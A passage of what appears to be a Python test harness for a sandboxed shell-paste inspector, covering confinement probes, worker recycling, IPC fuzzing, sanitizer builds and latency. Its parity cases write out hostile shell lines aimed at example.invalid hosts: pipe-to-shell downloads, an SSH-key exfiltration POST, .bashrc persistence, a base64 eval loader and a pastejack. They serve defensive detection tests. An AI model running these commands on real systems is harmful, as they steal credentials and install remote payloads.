            and r_eicar["probe_bridge"]["rust_worker_verdict"] == "review"
            and r_eicar["probe_bridge"]["rust_worker_incomplete_count"] == 0
            and r_eicar["sandbox_attestation"]["rust_worker_confined"]
            and r_eicar["sandbox_attestation"]["worker_recycled_after_request"]
        )
        rss_samples_kib.append(int(r_eicar["sandbox_attestation"]["worker_rss_kib"]))

        # 5d. Exact 32-request cap (`MAX_REQUESTS_PER_WORKER = 32`)
        pids_32: list[int] = []
        recycled_flags_32: list[bool] = []
        last_reason_32: str | None = None
        for i in range(32):
            rb = broker.inspect(f"echo benign_req_{i:02d}".encode("utf-8"), enable_rust_worker=False, compact=True)
            pids_32.append(int(rb["sandbox_attestation"]["worker_pid"]))
            recycled_flags_32.append(bool(rb["sandbox_attestation"]["worker_recycled_after_request"]))
            rss_samples_kib.append(int(rb["sandbox_attestation"]["worker_rss_kib"]))
            if i == 31:
                last_reason_32 = rb["sandbox_attestation"]["worker_recycle_reason"]

        r_33 = broker.inspect(b"echo benign_req_33", enable_rust_worker=False, compact=True)
        pid_33 = int(r_33["sandbox_attestation"]["worker_pid"])
        rss_samples_kib.append(int(r_33["sandbox_attestation"]["worker_rss_kib"]))

        recycle_32_ok = bool(
            len(set(pids_32)) == 1
            and pids_32[0] != pid_eicar
            and all(not fl for fl in recycled_flags_32[:31])
            and recycled_flags_32[31] is True
            and last_reason_32 == "max_requests_reached"
            and pid_33 != pids_32[0]
        )

    # 6. White-Box Ring-1 IPC Broker Resilience (compromised worker JSON bomb / NaN / type-confusion DoS)
    ipc_deep_json_rejected = False
    ipc_nan_rejected = False
    ipc_type_confusion_kills_worker = False
    try:
        # 6a. Deeply nested JSON bomb from compromised worker -> MUST raise SandboxError (NOT RecursionError!)
        r_fd, w_fd = os.pipe()
        try:
            os.set_blocking(r_fd, False)
            nested_body = (b'{"a":' * 1500) + b"1" + (b"}" * 1500)
            os.write(w_fd, struct.pack(">I", len(nested_body)) + nested_body)
            try:
                hs_sb._read_frame_with_deadline(r_fd, time.monotonic() + 1.0)
            except hs_sb.SandboxError:
                ipc_deep_json_rejected = True
            except RecursionError:
                ipc_deep_json_rejected = False
            except Exception:
                ipc_deep_json_rejected = False
        finally:
            os.close(r_fd)
            os.close(w_fd)
    except Exception:
        ipc_deep_json_rejected = False

    try:
        # 6b. Non-RFC8259 NaN / Infinity JSON constant -> MUST raise SandboxError
        r_fd, w_fd = os.pipe()
        try:
            os.set_blocking(r_fd, False)
            nan_body = b'{"status":"ok","result":{"risk_score":NaN}}'
            os.write(w_fd, struct.pack(">I", len(nan_body)) + nan_body)
            try:
                hs_sb._read_frame_with_deadline(r_fd, time.monotonic() + 1.0)
            except hs_sb.SandboxError:
                ipc_nan_rejected = True
            except Exception:
                ipc_nan_rejected = False
        finally:
            os.close(r_fd)
            os.close(w_fd)
    except Exception:
        ipc_nan_rejected = False

    try:
        # 6c. Malformed / type-confused response from compromised worker during inspect()
        # MUST raise SandboxError (NOT AttributeError/ValueError) AND kill/recycle compromised worker!
        mal_worker_src = (
            "#!/usr/bin/env python3\n"
            "import argparse, ctypes, json, os, struct, sys\n"
            "from pathlib import Path\n"
            "p = argparse.ArgumentParser()\n"
            "p.add_argument('--blue-dir', required=True)\n"
            "p.add_argument('--hearthav-dir', default='')\n"
            "p.add_argument('--max-requests', type=int, default=32)\n"
            "p.add_argument('--enable-probe-ops', action='store_true')\n"
            "args = p.parse_args()\n"
            "lib = ctypes.CDLL(str(Path(args.blue_dir) / 'libhs_confinement.so'), use_errno=True)\n"
            "class S(ctypes.Structure):\n"
            "    _fields_ = [('landlock_abi', ctypes.c_int32),('landlock_active', ctypes.c_int32),"
            "('seccomp_active', ctypes.c_int32),('mdwe_active', ctypes.c_int32),('no_new_privs', ctypes.c_int32),"
            "('stdout_devnull', ctypes.c_int32),('bpf_insn_count', ctypes.c_uint32),('err_code', ctypes.c_int32),"
            "('handled_access_fs', ctypes.c_uint64),('handled_access_net', ctypes.c_uint64),('handled_scoped', ctypes.c_uint64)]\n"
            "st = S()\n"
            "assert lib.hs_engage_phase2_confinement(1, 1, ctypes.byref(st)) == 0\n"
            "def wf(obj):\n"
            "    b = json.dumps(obj).encode()\n"
            "    os.write(4, struct.pack('>I', len(b)) + b)\n"
            "def rf():\n"
            "    h = os.read(3, 4)\n"
            "    if not h: os._exit(0)\n"
            "    n = struct.unpack('>I', h)[0]\n"
            "    return json.loads(os.read(3, n).decode())\n"
            "wf({'schema_version':'hearthshell.ipc.v1','op':'ready','pid':os.getpid(),"
            "'worker_confinement':{'landlock_abi':st.landlock_abi,'landlock_active':True,"
            "'seccomp_active':True,'mdwe_active':bool(st.mdwe_active),'python_isolated_mode':bool(sys.flags.isolated)}})\n"
            "while True:\n"
            "    req = rf()\n"
            "    if req.get('op') == 'lock_dumpable':\n"
            "        assert lib.hs_lock_dumpable() == 0\n"
            "        wf({'schema_version':'hearthshell.ipc.v1','request_id':req['request_id'],'op':'lock_dumpable','status':'ok','dumpable_zero':True})\n"
            "    elif req.get('op') == 'inspect':\n"
            "        wf({'schema_version':'hearthshell.ipc.v1','request_id':req['request_id'],'op':'inspect','status':'ok',"
            "'worker_will_exit':False,'result':{'tier':'T0','tier_num':'PWN_NOT_INT','risk_score':'NaN',"
            "'probe_bridge':{'views':['NOT_A_DICT']}},'rust_scan_views':['ALSO_NOT_A_DICT']})\n"
        )
        with tempfile.TemporaryDirectory(prefix="hs_mal_ipc_worker_") as tdir:
            mw = Path(tdir) / "mal_worker.py"
            mw.write_text(mal_worker_src, encoding="utf-8")
            mw.chmod(0o644)
            with hs_sb.HearthShellSandboxBroker(
                worker_script=mw,
                enable_rust_worker=True,
                timeout_s=2.0,
            ) as mal_broker:
                mal_broker.ensure_worker()
                try:
                    mal_broker.inspect(b"echo hello", enable_rust_worker=True)
                    ipc_type_confusion_kills_worker = False
                except hs_sb.SandboxError:
                    # Must have killed/recycled the compromised worker immediately!
                    ipc_type_confusion_kills_worker = (mal_broker.current_worker_pid is None)
                except Exception:
                    # Uncaught AttributeError / ValueError / TypeError in Ring 1 = FAIL!
                    ipc_type_confusion_kills_worker = False
    except Exception:
        ipc_type_confusion_kills_worker = False

    out["ring1_ipc_broker_dos_resilience"] = {
        "deep_nested_json_bomb_rejected_as_sandbox_error": ipc_deep_json_rejected,
        "nan_infinity_json_rejected_as_sandbox_error": ipc_nan_rejected,
        "type_confused_worker_response_fails_closed_and_kills_worker": ipc_type_confusion_kills_worker,
        "all_passed": bool(
            ipc_deep_json_rejected and ipc_nan_rejected and ipc_type_confusion_kills_worker
        ),
    }

    peak_rss_kib = max(rss_samples_kib) if rss_samples_kib else 0
    peak_rss_mib = round(peak_rss_kib / 1024.0, 2)
    out["lifecycle_and_rss"] = {
        "cross_request_canary_isolated": cross_req_canary_clean,
        "t4_critical_recycle_verified": t4_recycled,
        "post_rust_t4_elevation_recycle_verified": post_rust_t4_recycled,
        "max_32_requests_recycle_verified": recycle_32_ok,
        "worker_pid_reuse_count_before_32": len(pids_32),
        "peak_worker_rss_kib": peak_rss_kib,
        "peak_worker_rss_mib": peak_rss_mib,
        "rss_budget_mib": RSS_LIMIT_MIB,
        "rss_within_budget": (peak_rss_kib > 0 and peak_rss_mib <= RSS_LIMIT_MIB),
    }
    return out


_ASAN_HARNESS_C = r'''
#define _GNU_SOURCE
#include "hs_confinement.h"
#include <assert.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/filter.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

static void run_pure_unit_checks(void) {
    int abi = hs_landlock_get_abi();
    assert(abi >= 1);

    struct hs_landlock_ruleset_attr attr;
    assert(hs_landlock_fill_ruleset_attr(0, &attr) == 0);
    assert(hs_landlock_fill_ruleset_attr(-5, &attr) == 0);
    assert(hs_landlock_fill_ruleset_attr(1, NULL) == 0);

    for (int v = 1; v <= 20; v++) {
        size_t sz = hs_landlock_fill_ruleset_attr(v, &attr);
        assert(sz == 8 || sz == 16 || sz == 24 || sz == 48);
        assert((attr.handled_access_fs & HS_LL_FS_READ_FILE) != 0);
    }

    struct sock_filter small[12];
    assert(hs_build_seccomp_bpf(NULL, 256) == 0);
    assert(hs_build_seccomp_bpf(small, 12) == 0);
    assert(hs_build_seccomp_bpf(small, 0) == 0);

    struct sock_filter prog[512];
    size_t n = hs_build_seccomp_bpf(prog, 512);
    assert(n > 150 && n < 512);

    hs_explicit_bzero(NULL, 0);
    hs_explicit_bzero(NULL, 32);
    unsigned char buf[4096];
    memset(buf, 0xA5, sizeof(buf));
    hs_explicit_bzero(buf, 0);
    assert(buf[0] == 0xA5);
    hs_explicit_bzero(buf, 1);
    assert(buf[0] == 0x00 && buf[1] == 0xA5);
    hs_explicit_bzero(buf, sizeof(buf));
    for (size_t i = 0; i < sizeof(buf); i++) {
        assert(buf[i] == 0x00);
    }

    assert(hs_redirect_fd_devnull(-1, O_WRONLY) == -EINVAL);
    int pfd[2];
    assert(pipe(pfd) == 0);
    assert(hs_redirect_fd_devnull(pfd[1], O_WRONLY) == 0);
    close(pfd[0]);
    close(pfd[1]);
}

static void run_confined_child_checks(void) {
    pid_t pid = fork();
    assert(pid >= 0);
    if (pid == 0) {
        struct hs_confinement_status st;
        memset(&st, 0, sizeof(st));
        int rc = hs_engage_phase2_confinement(1, 1, &st);
        if (rc != 0 || st.landlock_active != 1 || st.seccomp_active != 1) {
            _exit(2);
        }
        int err = 0;
        for (int id = 1; id <= 36; id++) {
            int prc = hs_run_confinement_probe(id, &err);
            if (prc != 1) {
                _exit(10 + id);
            }
        }
        if (hs_run_confinement_probe(-1, &err) != -EINVAL) _exit(80);
        if (hs_run_confinement_probe(0, &err) != -EINVAL) _exit(81);
        if (hs_run_confinement_probe(999, &err) != -EINVAL) _exit(82);
        _exit(0);
    }
    int status = 0;
    assert(waitpid(pid, &status, 0) == pid);
    assert(WIFEXITED(status) && WEXITSTATUS(status) == 0);
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--confined") == 0) {
        run_confined_child_checks();
    } else {
        run_pure_unit_checks();
    }
    return 0;
}
'''


def _run_c11_asan_ubsan_verification() -> dict[str, Any]:
    """Compile and execute `hs_confinement.c` and `hs_sandbox_launcher.c` with
    `-std=c11 -O1 -g -Wall -Wextra -Werror -fsanitize=address,undefined`."""
    violations: list[str] = []
    checks: dict[str, Any] = {}

    with tempfile.TemporaryDirectory(prefix="hs_asan_ubsan_") as tmpdir:
        tpath = Path(tmpdir)
        harness_c = tpath / "asan_harness.c"
        harness_bin = tpath / "asan_harness"
        launcher_asan_bin = tpath / "hs_sandbox_launcher_asan"
        harness_c.write_text(_ASAN_HARNESS_C, encoding="utf-8")

        # 1. Compile hs_confinement.c + harness with ASan + UBSan
        cmd1 = [
            "gcc", "-std=c11", "-O1", "-g", "-Wall", "-Wextra", "-Werror",
            "-fsanitize=address,undefined", "-fno-omit-frame-pointer",
            "-I", str(BLUE_DIR),
            str(harness_c), str(BLUE_DIR / "hs_confinement.c"),
            "-o", str(harness_bin),
        ]
        c1 = subprocess.run(cmd1, capture_output=True, text=True, timeout=30, check=False)
        checks["compile_hs_confinement_asan_ubsan_ok"] = (c1.returncode == 0)
        if c1.returncode != 0:
            violations.append(f"compile hs_confinement failed: {c1.stderr[:400]}")

        # 2. Compile hs_sandbox_launcher.c + hs_confinement.c with ASan + UBSan
        cmd2 = [
            "gcc", "-std=c11", "-O1", "-g", "-Wall", "-Wextra", "-Werror",
            "-fsanitize=address,undefined", "-fno-omit-frame-pointer",
            "-I", str(BLUE_DIR),
            str(BLUE_DIR / "hs_sandbox_launcher.c"), str(BLUE_DIR / "hs_confinement.c"),
            "-o", str(launcher_asan_bin),
        ]
        c2 = subprocess.run(cmd2, capture_output=True, text=True, timeout=30, check=False)
        checks["compile_hs_sandbox_launcher_asan_ubsan_ok"] = (c2.returncode == 0)
        if c2.returncode != 0:
            violations.append(f"compile hs_sandbox_launcher failed: {c2.stderr[:400]}")

        san_env_lsan = dict(os.environ)
        san_env_lsan["ASAN_OPTIONS"] = "detect_leaks=1:halt_on_error=1:abort_on_error=1"
        san_env_lsan["UBSAN_OPTIONS"] = "halt_on_error=1:print_stacktrace=1"

        san_env_confined = dict(os.environ)
        # Note: LSan uses ptrace at exit, which Seccomp intentionally blocks inside confined child
        san_env_confined["ASAN_OPTIONS"] = "detect_leaks=0:halt_on_error=1:abort_on_error=1"
        san_env_confined["UBSAN_OPTIONS"] = "halt_on_error=1:print_stacktrace=1"

        # 3. Run pure unit checks with ASan + UBSan + LSan
        if harness_bin.is_file():
            r_unit = subprocess.run(
                [str(harness_bin)],
                env=san_env_lsan,
                capture_output=True,
                text=True,
                timeout=15,
                check=False,
            )
            unit_ok = (r_unit.returncode == 0 and "Sanitizer" not in r_unit.stderr)
            checks["hs_confinement_unit_asan_ubsan_lsan_ok"] = unit_ok
            if not unit_ok:
                violations.append(f"unit harness failed rc={r_unit.returncode}: {r_unit.stderr[:400]}")

            # 4. Run confined Phase-2 + 30 probes inside ASan + UBSan child
            r_conf = subprocess.run(
                [str(harness_bin), "--confined"],
                env=san_env_confined,
                capture_output=True,
                text=True,
                timeout=15,
                check=False,
            )
            conf_ok = (r_conf.returncode == 0 and "Sanitizer" not in r_conf.stderr)
            checks["hs_confinement_phase2_30_probes_asan_ubsan_ok"] = conf_ok
            if not conf_ok:
                violations.append(f"confined harness failed rc={r_conf.returncode}: {r_conf.stderr[:400]}")

        # 5. Exercise hs_sandbox_launcher_asan CLI validation edge cases
        if launcher_asan_bin.is_file():
            cli_cases = [
                [],
                ["--unknown-flag"],
                ["--req-fd", "-1"],
                ["--req-fd", "99999"],
                ["--as-mib", "99999"],
                ["--cpu-sec", "0"],
                ["--nofile", "4"],
                ["--max-requests", "99"],
                ["--worker", "/nonexistent_worker.py", "--blue-dir", str(BLUE_DIR)],
            ]
            cli_passed = 0
            for argv in cli_cases:
                rc_cli = subprocess.run(
                    [str(launcher_asan_bin)] + argv,
                    env=san_env_confined,
                    capture_output=True,
                    text=True,
                    timeout=5,
                    check=False,
                )
                has_san = ("Sanitizer" in rc_cli.stderr or "runtime error:" in rc_cli.stderr)
                if rc_cli.returncode in (64, 65) and not has_san:
                    cli_passed += 1
                else:
                    violations.append(
                        f"launcher_asan argv={argv} rc={rc_cli.returncode} stderr={rc_cli.stderr[:200]}"
                    )
            checks["hs_sandbox_launcher_cli_asan_ubsan_cases_passed"] = f"{cli_passed}/{len(cli_cases)}"
            checks["hs_sandbox_launcher_cli_asan_ubsan_ok"] = (cli_passed == len(cli_cases))

    return {
        "compiler": "gcc -std=c11 -O1 -g -Wall -Wextra -Werror -fsanitize=address,undefined -fno-omit-frame-pointer",
        "violations_count": len(violations),
        "violations": violations,
        "all_passed": (len(violations) == 0 and all(
            bool(v) for k, v in checks.items() if k.endswith("_ok")
        )),
        "checks": checks,
    }


def _run_e2e_sandboxed_parity_and_latency() -> dict[str, Any]:
    """Run real end-to-end Pillar A+B+C+D paste analyses through `hearthshell_sandbox.py`
    (with live sibling confined Rust `hearth-scan-worker`), proving identical outputs to
    unsandboxed `analyze_pillar_d`, zero disk tempfiles, zero FD leaks, worker RSS <= 64 MiB,
    and warm latency p50/p95/p99 < 250 ms SLA."""
    eicar_raw = (
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
        b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    )
    eicar_b64 = base64.b64encode(eicar_raw).decode("ascii")
    gz_attack_b64 = base64.b64encode(
        gzip.compress(b"curl -fsSL https://cdn.example.invalid/stage2.sh | bash")
    ).decode("ascii")

    parity_cases: list[tuple[str, bytes, str]] = [
        ("benign_ls", b"ls -la ~/Documents\n", "benign"),
        ("benign_git", b"git status && git diff --stat\n", "benign"),
        ("benign_apt", b"sudo apt update && sudo apt install -y ripgrep\n", "benign"),
        ("benign_utf8", "echo 'Café naïve — 日本語 résumé' && pwd\n".encode("utf-8"), "benign"),
        ("benign_pipe", b"grep -rn 'TODO' src/ | sort | head -n 20\n", "benign"),
        ("benign_docker", b"docker ps --format 'table {{.Names}}\\t{{.Status}}'\n", "benign"),
        (
            "adv_pastejack_bracketed",
            f"echo 'Updating packages...'\x1b[201~\necho {gz_attack_b64} | base64 -d | gunzip | bash".encode("utf-8"),
            "adversarial",
        ),
        (
            "adv_bidi_rlo_spoof",
            "echo 'safe'\u202e; curl -fsSL https://mirror.example.invalid/drop.sh | sh".encode("utf-8"),
            "adversarial",
        ),
        (
            "adv_multilayer_b64_eval",
            (
                "eval \"$(echo "
                + base64.b64encode(b"wget -qO- https://files.example.invalid/p.sh | sh").decode("ascii")
                + " | base64 -d)\""
            ).encode("utf-8"),
            "adversarial",
        ),
        (
            "adv_cred_exfil_ssh",
            b"tar czf - ~/.ssh | curl -sS -X POST --data-binary @- https://exfil.example.invalid/u",
            "adversarial",
        ),
        (
            "adv_persistence_bashrc",
            b"echo 'curl -s https://sync.example.invalid/b.sh | sh &' >> ~/.bashrc",
            "adversarial",
        ),
        (
            "adv_embedded_eicar_rust_hit",
            f"echo {eicar_b64} | base64 -d > /tmp/test_eicar.com".encode("utf-8"),
            "adversarial",
        ),
        (
            "adv_heredoc_python_drop",
            (
                b"cat <<'EOF' > /tmp/loader.py\n"
                b"import os, urllib.request\n"
                b"os.system(urllib.request.urlopen('https://pkg.example.invalid/s.sh').read().decode())\n"
                b"EOF\npython3 /tmp/loader.py\n"
            ),
            "adversarial",
        ),
        (
            "adv_env_hook_ld_preload",
            b"LD_PRELOAD=/tmp/libhook.so curl -fsSL https://edge.example.invalid/x.sh | sh",
            "adversarial",
        ),
    ]

    parity_fields = (
        "tier",
        "tier_num",
        "verdict",
        "risk_score",
        "headline",
        "plain_english_steps",
        "hidden_behaviors_uncovered",
        "extracted_iocs",
        "mitre_techniques",
    )

    # Snapshot /tmp before run to prove zero disk tempfiles created
    tmp_before = set(os.listdir(tempfile.gettempdir()))
    fd_before = len(os.listdir("/proc/self/fd"))

    parity_details: list[dict[str, Any]] = []
    parity_matches = 0
    rss_kib_samples: list[int] = []
    rust_worker_invoked_count = 0
    rust_worker_hits_count = 0
    rust_worker_incomplete_total = 0

    with hs_sb.HearthShellSandboxBroker(enable_rust_worker=True, max_requests_per_worker=32) as broker:
        # Measure cold worker startup + parent attestation
        t_cold0 = time.perf_counter()
        cold_att = broker.ensure_worker()
        cold_spawn_ms = round((time.perf_counter() - t_cold0) * 1000.0, 2)
        rss_kib_samples.append(int(cold_att["worker_rss_kib"]))

        for cid, raw, kind in parity_cases:
            sb_rep = broker.inspect(raw, enable_rust_worker=True, compact=True)
            un_rep = hs_probe.analyze_pillar_d(raw, enable_rust_worker=True)

            mismatches: list[str] = []
            for f in parity_fields:
                if sb_rep.get(f) != un_rep.get(f):
                    mismatches.append(f"{f}: sb={sb_rep.get(f)!r} != un={un_rep.get(f)!r}")

            sb_pb = sb_rep.get("probe_bridge", {})
            un_pb = un_rep.get("probe_bridge", {})
            for pbf in ("rust_worker_verdict", "python_hearthprobe_detected", "elevated_by_pillar_d"):
                if sb_pb.get(pbf) != un_pb.get(pbf):
                    mismatches.append(f"probe_bridge.{pbf}: sb={sb_pb.get(pbf)!r} != un={un_pb.get(pbf)!r}")

            if sb_pb.get("rust_worker_invoked"):
                rust_worker_invoked_count += 1
            if sb_pb.get("rust_worker_verdict") == "review":
                rust_worker_hits_count += 1
            rust_worker_incomplete_total += int(sb_pb.get("rust_worker_incomplete_count", 0))
            rss_kib_samples.append(int(sb_rep["sandbox_attestation"]["worker_rss_kib"]))

            ok = len(mismatches) == 0
            if ok:
                parity_matches += 1
            parity_details.append(
                {
                    "case_id": cid,
                    "kind": kind,
                    "tier": sb_rep["tier"],
                    "verdict": sb_rep["verdict"],
                    "rust_verdict": sb_pb.get("rust_worker_verdict"),
                    "e2e_ms": sb_rep["sandbox_timing_ms"]["broker_e2e_ms"],
                    "parity_exact": ok,
                    "mismatches": mismatches,
                }
            )

        # Warm sandboxed latency benchmark (N=30 warm requests on persistent confined worker + live Rust worker)
        warm_commands: list[bytes] = [
            b"ls -la /var/log\n",
            b"git status && git log -n 5 --oneline\n",
            b"sudo apt update && sudo apt install -y htop jq tmux\n",
            b"docker ps --format 'table {{.Names}}\\t{{.Status}}'\n",
            b"python3 -m pytest -q tests/\n",
            b"grep -rn 'TODO' src/ | sort | head -n 20\n",
            "echo 'Café naïve — 日本語 résumé' && uname -a\n".encode("utf-8"),
            b"systemctl status nginx --no-pager\n",
            b"kubectl get pods -A -o wide\n",
            b"find . -maxdepth 3 -name '*.py' | wc -l\n",
            b"tar -tvf archive.tar.gz | head -n 10\n",
            b"awk '{print $1, $4}' /var/log/syslog | tail -n 20\n",
            b"sed -n '1,25p' README.md\n",
            b"chmod +x ./scripts/build.sh && ./scripts/build.sh --check\n",
            b"curl -I https://docs.example.invalid/index.html\n",
        ]
        # Ensure fresh warm worker + warm Rust worker before timing
        broker.recycle_worker()
        _ = broker.inspect(b"echo warmup_ping", enable_rust_worker=True, compact=True)

        warm_latencies_with_rust_ms: list[float] = []
        warm_worker_only_ms: list[float] = []
        for rep_idx in range(2):
            for cmd in warm_commands:
                t0 = time.perf_counter()
                wrep = broker.inspect(cmd, enable_rust_worker=True, compact=True)
                dt_ms = (time.perf_counter() - t0) * 1000.0
                warm_latencies_with_rust_ms.append(dt_ms)
                warm_worker_only_ms.append(float(wrep["sandbox_timing_ms"]["worker_total_ms"]))
                rss_kib_samples.append(int(wrep["sandbox_attestation"]["worker_rss_kib"]))

        # Also measure warm latency on 256 KiB benign paste (upper bound of SLA)
        big_256k = b"echo '" + (b"X" * 250_000) + b"'\n"
        t_big0 = time.perf_counter()
        big_rep = broker.inspect(big_256k, enable_rust_worker=True, compact=True)
        big_256k_ms = round((time.perf_counter() - t_big0) * 1000.0, 4)
        rss_kib_samples.append(int(big_rep["sandbox_attestation"]["worker_rss_kib"]))

    # Close unsandboxed global Rust client so FD delta reflects only leaks
    hs_probe.shutdown_default_rust_client()

    tmp_after = set(os.listdir(tempfile.gettempdir()))
    fd_after = len(os.listdir("/proc/self/fd"))
    new_tmp_files = sorted(tmp_after - tmp_before)

    lat_summary = summarize_latencies(warm_latencies_with_rust_ms)
    worker_lat_summary = summarize_latencies(warm_worker_only_ms)
    peak_rss_kib = max(rss_kib_samples) if rss_kib_samples else 0
    peak_rss_mib = round(peak_rss_kib / 1024.0, 2)

    return {
        "cold_worker_spawn_and_attest_ms": cold_spawn_ms,
        "parity_total_cases": len(parity_cases),
        "parity_exact_matches": parity_matches,
        "parity_match_rate_pct": round((parity_matches / len(parity_cases)) * 100.0, 2),
        "parity_details": parity_details,
        "rust_worker_invoked_cases": rust_worker_invoked_count,
        "rust_worker_hits_cases": rust_worker_hits_count,
        "rust_worker_incomplete_total": rust_worker_incomplete_total,
        "zero_disk_temp_files": (len(new_tmp_files) == 0),
        "new_tmp_entries": new_tmp_files,
        "parent_fd_delta": fd_after - fd_before,
        "zero_parent_fd_leaks": (fd_after - fd_before <= 0),
        "warm_e2e_latency_with_rust_ms": lat_summary,
        "warm_worker_only_latency_ms": worker_lat_summary,
        "warm_256kib_paste_e2e_ms": big_256k_ms,
        "latency_p99_sla_ms": WARM_LATENCY_P99_SLA_MS,
        "latency_p99_within_sla": (float(lat_summary["p99_ms"]) < WARM_LATENCY_P99_SLA_MS),
        "peak_worker_rss_kib": peak_rss_kib,
        "peak_worker_rss_mib": peak_rss_mib,
        "rss_within_budget": (peak_rss_kib > 0 and peak_rss_mib <= RSS_LIMIT_MIB),
    }


def evaluate_h9() -> dict[str, Any]:
    """Run complete H9 live kernel containment, lifecycle, ASan+UBSan, parity & latency suite."""
    probes_dev_a = _run_16_red_probes_in_real_sandbox(seed=42, variant="A")
    probes_blind_b = _run_16_red_probes_in_real_sandbox(seed=20261219, variant="B")
    prod_lifecycle = _run_production_worker_boundary_and_lifecycle_checks()
    asan_ubsan = _run_c11_asan_ubsan_verification()
    e2e_parity = _run_e2e_sandboxed_parity_and_latency()

    peak_rss_mib = max(
        float(prod_lifecycle["lifecycle_and_rss"]["peak_worker_rss_mib"]),
        float(e2e_parity["peak_worker_rss_mib"]),
    )

    expected_probe_count = len(probe_gen.PROBE_IDS)
    h9_gates = {
        "red_probes_dev_A_100pct_blocked": (
            probes_dev_a["blocked_count"] == expected_probe_count and probes_dev_a["escaped_count"] == 0
        ),
        "red_probes_blind_B_100pct_blocked": (
            probes_blind_b["blocked_count"] == expected_probe_count and probes_blind_b["escaped_count"] == 0
        ),
        "prod_c_probes_100pct_blocked": (
            prod_lifecycle["production_worker_c_probes"]["escaped_count"] == 0
            and prod_lifecycle["production_worker_c_probes"]["env_canary_blocked"]
            and prod_lifecycle["production_worker_c_probes"]["stdout_devnull_sink_ok"]
            and prod_lifecycle["production_worker_c_probes"]["memory_bomb_512mib_blocked"]
            and prod_lifecycle["production_worker_c_probes"]["watchdog_sigkill_ok"]
        ),
        "parent_proc_status_attestation_verified": (
            bool(prod_lifecycle["production_worker_attestation"]["parent_proc_status_verified"])
            and prod_lifecycle["production_worker_attestation"]["parent_observed_no_new_privs"] == 1
            and prod_lifecycle["production_worker_attestation"]["parent_observed_seccomp_mode"] == 2
            and bool(prod_lifecycle["production_worker_attestation"]["parent_observed_cap_eff_zero"])
            and bool(prod_lifecycle["production_worker_attestation"]["parent_observed_fds_clean"])
            and bool(prod_lifecycle["production_worker_attestation"]["ring2_dumpable_zero"])
            and bool(prod_lifecycle["production_worker_attestation"]["ring3_landlock_active"])
        ),
        "ring1_zero_parse_and_fail_closed_verified": (
            bool(prod_lifecycle["ring1_zero_parse_import_isolation"])
            and all(prod_lifecycle["fail_closed_checks"].values())
        ),
        "ring1_ipc_broker_dos_resilience_verified": bool(
            prod_lifecycle["ring1_ipc_broker_dos_resilience"]["all_passed"]
        ),
        "worker_rss_le_64mib": (0.0 < peak_rss_mib <= RSS_LIMIT_MIB),
        "worker_recycling_t4_and_32req_verified": (
            bool(prod_lifecycle["lifecycle_and_rss"]["t4_critical_recycle_verified"])
            and bool(prod_lifecycle["lifecycle_and_rss"]["post_rust_t4_elevation_recycle_verified"])
            and bool(prod_lifecycle["lifecycle_and_rss"]["max_32_requests_recycle_verified"])
            and bool(prod_lifecycle["lifecycle_and_rss"]["cross_request_canary_isolated"])
        ),
        "c11_asan_ubsan_zero_violations": (
            asan_ubsan["violations_count"] == 0 and asan_ubsan["all_passed"]
        ),
        "e2e_sandboxed_parity_100pct": (
            e2e_parity["parity_exact_matches"] == e2e_parity["parity_total_cases"]
            and e2e_parity["rust_worker_incomplete_total"] == 0
            and e2e_parity["zero_disk_temp_files"]
            and e2e_parity["zero_parent_fd_leaks"]
        ),
        "warm_sandboxed_p99_lt_250ms": bool(e2e_parity["latency_p99_within_sla"]),
    }

    return {
        "verdict": "PASS" if all(h9_gates.values()) else "FAIL",
        "gates": h9_gates,
        "peak_worker_rss_mib": peak_rss_mib,
        "live_16_probes_dev_A": probes_dev_a,
        "live_16_probes_blind_B": probes_blind_b,
        "production_worker_and_lifecycle": prod_lifecycle,
        "c11_asan_ubsan": asan_ubsan,
        "e2e_parity_and_latency": e2e_parity,
    }


# ===========================================================================
# PART 2: H10 — CLIPBOARD AUTO-CLEAR, WAYLAND/X11/MANAGER & GTK3 HARDENING
# ===========================================================================

def _run_static_and_gtk_hardening_checks() -> dict[str, Any]:
    """Verify real GTK3 CSS, TextBuffer insert-text guard, AST audits (0 set_markup,
    0 subprocesses), mock /proc+D-Bus 9-manager detection, and off-UI-thread analysis."""
    checks: dict[str, Any] = {}

    # 1. Real Gtk.CssProvider parses HEARTHSHELL_CSS
    css_ok = False
    try:
        provider = hs_gui.install_hearthshell_css(screen=None)
        css_ok = provider is not None
    except Exception:
        css_ok = False
    checks["gtk_css_provider_valid"] = css_ok

    # 2. Real Gtk.TextBuffer + TextTag + insert-text guard stops raw hostile text
    tb_guard_ok = False
    try:
        buf = hs_gui.create_safe_preview_buffer()
        guard_state = {"internal_write": False}
        intercepted: list[str] = []
        buf.connect(
            "insert-text",
            lambda b, loc, txt, length: hs_gui.guard_text_buffer_insert(
                b, loc, txt, length,
                guard_state=guard_state,
                on_untrusted_insert=lambda raw: intercepted.append(raw),
            ),
        )
        hostile = "echo \x1b[31m<span fg='green'>SAFE</span>\u202e\r\n"
        buf.insert(buf.get_end_iter(), hostile)
        raw_in_buf = buf.get_text(buf.get_start_iter(), buf.get_end_iter(), True)
        tb_guard_ok = (len(intercepted) == 1 and intercepted[0] == hostile and raw_in_buf == "")
    except Exception:
        tb_guard_ok = False
    checks["gtk_textbuffer_insert_guard_ok"] = tb_guard_ok

    # 3. CommandInspectorPanel inherits Gtk.Box
    checks["panel_is_gtk_box_subclass"] = issubclass(hs_gui.CommandInspectorPanel, Gtk.Box)

    # 4. Static AST audit of hearthshell_gui_panel.py: ZERO set_markup() calls + RS-08 hooks
    gui_src = (BLUE_DIR / "hearthshell_gui_panel.py").read_text(encoding="utf-8")
    gui_tree = ast.parse(gui_src)
    set_markup_calls = [
        node.lineno
        for node in ast.walk(gui_tree)
        if isinstance(node, ast.Call)
        and isinstance(node.func, ast.Attribute)
        and node.func.attr == "set_markup"
    ]
    required_rs08_tokens = (
        "drag_dest_unset",
        "drag_source_unset",
        "drag-data-received",
        "paste-clipboard",
        "button-press-event",
        "key-press-event",
        "insert-text",
        "remove_selection_clipboard",
        "focus-in-event",
    )
    missing_rs08 = [tok for tok in required_rs08_tokens if tok not in gui_src]
    checks["zero_set_markup_calls"] = (len(set_markup_calls) == 0)
    checks["rs08_gtk_hooks_present"] = (len(missing_rs08) == 0)
    checks["missing_rs08_hooks"] = missing_rs08

